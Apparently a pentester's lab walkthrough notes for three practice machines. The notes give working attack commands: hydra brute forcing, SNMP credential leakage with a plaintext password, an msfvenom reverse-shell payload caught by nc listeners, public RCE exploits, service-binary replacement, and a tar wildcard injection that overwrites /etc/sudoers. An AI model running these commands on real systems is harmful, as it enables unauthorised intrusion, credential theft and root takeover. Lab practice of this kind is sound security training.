hydra -P /usr/share/wordlists/seclists/Discovery/SNMP/common-snmp-community-strings.txt snmp://192.168.135.15

snmpwalk -v2c -c public 192.168.135.156 NET-SNMP-EXTEND-MIB::nsExtendObjects

---

## Pascha (192.168.135.155) — Windows

**Ports:** 80, 9099, 9999

**Initial Access**

- Port 9099 → Mobile Mouse 3.6.0.4 RCE (EDB-51010)
- Generate payload: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=... LPORT=9099 -f exe -o met.exe`
- Host payload via `python -m http.server 8080`
- Run exploit: `python 51010.py --target <IP> --file met.exe --lhost <LHOST>`
- Catch shell with `rlwrap nc -nlvp 9099`

**PrivEsc**

- PowerUp → `GPGOrchestrator` service binary (`GPGService.exe`) writable by BUILTIN\Users, runs as SYSTEM, restartable
- Generate new payload on port 9999, replace binary, restart service
- Catch SYSTEM shell on `rlwrap nc -nlvp 9999`

---

## Frankfurt (192.168.135.156) — Linux

**Ports:** 21, 22, 80, 161/udp, 8083, 8443

**Initial Access + PrivEsc (direct root)**

- SNMP community string `public` (hydra brute)
- `snmpwalk -v2c -c public <IP> NET-SNMP-EXTEND-MIB::nsExtendObjects` → leaks creds `jack:3PUKsX98BMupBiCf`
- Port 8083 → VestaCP login with jack's creds
- VestaCP RCE exploit → instant root shell

---

## Charlie (192.168.135.157) — Linux

**Ports:** 21, 22, 80, 20000

**Initial Access**

- Anonymous FTP → download PDFs from `/backup`
- `exiftool *.pdf | grep Author` → usernames: Cassie, Mark, Robert
- Hydra FTP brute (users as passwords) → `cassie:cassie`
- Port 20000 → Usermin, login with cassie's creds
- Usermin 1.820 Authenticated RCE (EDB-50234) → shell as cassie

**PrivEsc — Tar Wildcard**

- Cron (every 2 min, runs as root): `cd /opt/admin && tar -zxf /tmp/backup.tar.gz *`
- In `/opt/admin`:

```bash
echo "" > '--checkpoint=1'
echo "" > '--checkpoint-action=exec=sh shell.sh'
echo "echo 'cassie ALL=(root) NOPASSWD: ALL' > /etc/sudoers" > shell.sh
```

- Wait for cron → `sudo su -`